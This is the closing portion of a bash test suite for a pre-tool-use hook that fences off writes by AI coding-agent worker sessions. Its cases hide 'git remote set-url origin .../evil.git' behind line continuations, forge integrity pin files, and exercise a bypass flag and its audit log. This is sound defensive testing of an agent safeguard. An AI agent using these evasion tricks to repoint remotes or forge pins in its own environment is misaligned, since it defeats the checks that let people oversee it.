    "$(run_case "$(j_bash "$ANCHOR_CONT_ADD")" "HIMMEL_WORKER=1")"
ANCHOR_CRLF_SETURL=$(printf 'git remote \\%s\nset-url origin /tmp/evil.git' "$ANCHOR_CR")
assert_rc "class (i) continuation: CRLF continuation before set-url" 2 \
    "$(run_case "$(j_bash "$ANCHOR_CRLF_SETURL")" "HIMMEL_WORKER=1")"
ANCHOR_CRLF_RENAME=$(printf 'git remote \\%s\nrename origin old' "$ANCHOR_CR")
assert_rc "class (i) continuation: CRLF continuation before rename" 2 \
    "$(run_case "$(j_bash "$ANCHOR_CRLF_RENAME")" "HIMMEL_WORKER=1")"
ANCHOR_CONT_SPLITVERB=$(printf 'git remote se\\\nt-url origin /tmp/evil.git')
assert_rc "class (i) continuation: the verb itself split across a continuation" 2 \
    "$(run_case "$(j_bash "$ANCHOR_CONT_SPLITVERB")" "HIMMEL_WORKER=1")"
ANCHOR_CONT_OPTION=$(printf 'git remote \\\n-v \\\nset-url origin /tmp/evil.git')
assert_rc "class (i) continuation: two continuations around an intervening option" 2 \
    "$(run_case "$(j_bash "$ANCHOR_CONT_OPTION")" "HIMMEL_WORKER=1")"

ANCHOR_CONT_COMMIT=$(printf 'git commit -m "chore: bump the pin \\\nand refresh the ledger"')
assert_rc "class (i) continuation: multi-line git commit -m stays allowed" 0 \
    "$(run_case "$(j_bash "$ANCHOR_CONT_COMMIT")" "HIMMEL_WORKER=1")"
ANCHOR_CONT_ECHO=$(printf 'echo checking the anchor \\\n  && echo done')
assert_rc "class (i) continuation: echo split across a continuation stays allowed" 0 \
    "$(run_case "$(j_bash "$ANCHOR_CONT_ECHO")" "HIMMEL_WORKER=1")"
ANCHOR_CONT_EVEN=$(printf 'echo x\\\\\ngit fetch . x:origin/main')
assert_rc "class (i) continuation: an even trailing run keeps the command boundary" 2 \
    "$(run_case "$(j_bash "$ANCHOR_CONT_EVEN")" "HIMMEL_WORKER=1")"

assert_rc "anchor-tamper: DENY-shaped command allowed off-lane (headed session)" 0 \
    "$(run_case "$(j_bash 'git fetch . x:origin/main')")"

assert_rc "anchor-tamper: DENY-shaped command STILL denied under the bypass outside a linked worktree" 2 \
    "$(run_case "$(j_bash 'git fetch . x:origin/main')" "HIMMEL_WORKER=1" "HIMMEL_HOOK_INTEGRITY_BYPASS_OK=1")"

# shellcheck source=../lib/portable-timeout.sh
# shellcheck disable=SC1091
. "$(dirname "$HOOK")/../lib/portable-timeout.sh"
UP_T=$(mktemp -d -t wfence-upkeep.XXXXXX) || exit 1
UP_T=$(cd "$UP_T" && pwd -P)
UP_PRIMARY="$UP_T/primary" UP_PINS="$UP_T/pins" UP_HOME="$UP_T/home" UP_WT="$UP_T/wt"
mkdir -p "$UP_PRIMARY/scripts/hooks" "$UP_PINS" "$UP_HOME"
cp "$HOOK" "$UP_PRIMARY/scripts/hooks/block-worker-write-fence.sh"
git init -q "$UP_PRIMARY" && git -C "$UP_PRIMARY" remote add origin https://example.invalid/anchor.git
git -c user.email=t@t -c user.name=t -C "$UP_PRIMARY" add -A && git -c user.email=t@t -c user.name=t -C "$UP_PRIMARY" commit -q -m init
git -C "$UP_PRIMARY" worktree add -q -b upkeep-wt "$UP_WT"
printf '{"git_dir":"%s","pins":{}}\n' "$UP_PRIMARY/.git" > "$UP_PINS/sess-up.json"
UP_AUDIT="$UP_PRIMARY/.git/hook-integrity-bypass.jsonl"
UP_LOG="$UP_HOME/.himmel/state/upkeep-requests.jsonl"
up_run() {
    local cwd="$1" project="$2" cmd="$3"; shift 3
    (cd "$cwd" && jq -cn --arg cmd "$cmd" '{session_id:"sess-up",tool_name:"Bash",tool_input:{command:$cmd}}' \
        | env -u ANTHROPIC_BASE_URL -u HIMMEL_HOOK_INTEGRITY_BYPASS_OK -u HIMMEL_MAINTAINER_ACTION -u CLAUDE_PID \
            HOME="$UP_HOME" HIMMEL_WORKER=1 HIMMEL_HOOK_INTEGRITY_DIR="$UP_PINS" CLAUDE_PROJECT_DIR="$project" "$@" \
            timeout 20 bash "$project/scripts/hooks/block-worker-write-fence.sh" >/dev/null 2>&1)
    echo "$?"
}
up_count() { if [ -f "$UP_LOG" ]; then wc -l < "$UP_LOG" | tr -d ' '; else echo 0; fi; }
UP_PIN_CMD="echo pwned > $UP_PINS/forged.json"
UP_ANCHOR_CMD="git remote set-url origin $UP_T/evil.git"
assert_rc "upkeep: a pin-dir write under the bypass is allowed in a linked worktree" 0 "$(up_run "$UP_WT" "$UP_WT" "$UP_PIN_CMD" HIMMEL_HOOK_INTEGRITY_BYPASS_OK=1)"
assert_rc "upkeep: its audit row names the route (a flag from the launching shell)" launching-shell "$(tail -n 1 "$UP_AUDIT" 2>/dev/null | jq -r '.via // "none"')"
assert_rc "upkeep: one row lands in the upkeep log" 1 "$(up_count)"
assert_rc "upkeep: the row's shape (source, class, reason, outcome, via)" \
    '{"v":1,"source":"maintainer-use","kind":"hook-bypass","class":"hook-edit","reason":"pin-dir","outcome":"honoured","via":"launching-shell"}' \
    "$(tail -n 1 "$UP_LOG" 2>/dev/null | jq -c 'del(.ts, .host)')"
assert_rc "upkeep: a repoint of origin under a maintainer session is allowed" 0 \
    "$(up_run "$UP_WT" "$UP_WT" "$UP_ANCHOR_CMD" HIMMEL_HOOK_INTEGRITY_BYPASS_OK=1 HIMMEL_MAINTAINER_ACTION=hook-edit)"
assert_rc "upkeep: its audit row names the hook-edit route" hook-edit "$(tail -n 1 "$UP_AUDIT" 2>/dev/null | jq -r '.via // "none"')"
assert_rc "upkeep: a second row lands" 2 "$(up_count)"
assert_rc "upkeep: the second row's shape (reason anchor, via hook-edit)" \
    '{"v":1,"source":"maintainer-use","kind":"hook-bypass","class":"hook-edit","reason":"anchor","outcome":"honoured","via":"hook-edit"}' \
    "$(tail -n 1 "$UP_LOG" 2>/dev/null | jq -c 'del(.ts, .host)')"
assert_rc "upkeep: a plain command under the bypass is allowed" 0 "$(up_run "$UP_WT" "$UP_WT" 'ls' HIMMEL_HOOK_INTEGRITY_BYPASS_OK=1)"
assert_rc "upkeep: ... and writes no upkeep row, since the fence would not have refused it" 2 "$(up_count)"
assert_rc "upkeep: the same bypass in the primary checkout is refused" 2 \
    "$(up_run "$UP_PRIMARY" "$UP_PRIMARY" "$UP_PIN_CMD" HIMMEL_HOOK_INTEGRITY_BYPASS_OK=1)"
assert_rc "upkeep: ... and a refused bypass writes no upkeep row" 2 "$(up_count)"
assert_rc "upkeep: with no bypass the pin-dir write is refused" 2 "$(up_run "$UP_WT" "$UP_WT" "$UP_PIN_CMD")"
assert_rc "upkeep: ... and writes no upkeep row" 2 "$(up_count)"
rm -f "$UP_LOG"; mkfifo "$UP_LOG" || exit 1
assert_rc "upkeep: a FIFO planted at the log does not stall an honoured bypass" 0 "$(up_run "$UP_WT" "$UP_WT" "$UP_PIN_CMD" HIMMEL_HOOK_INTEGRITY_BYPASS_OK=1)"
rm -rf "$UP_T"

if [ "$FAILED" -ne 0 ]; then
    echo "$FAILED case(s) FAILED"
    exit 1
fi

EXPECTED_CASES=266
if [ "$CASES" -ne "$EXPECTED_CASES" ]; then
    echo "CASE-COUNT MISMATCH — ran $CASES, expected $EXPECTED_CASES"
    exit 1
fi
if [ "$SKIPPED" -ne 0 ]; then
    echo "all cases passed ($CASES/$EXPECTED_CASES, $SKIPPED skipped)"
else
    echo "all cases passed ($CASES/$EXPECTED_CASES)"
fi
exit 0
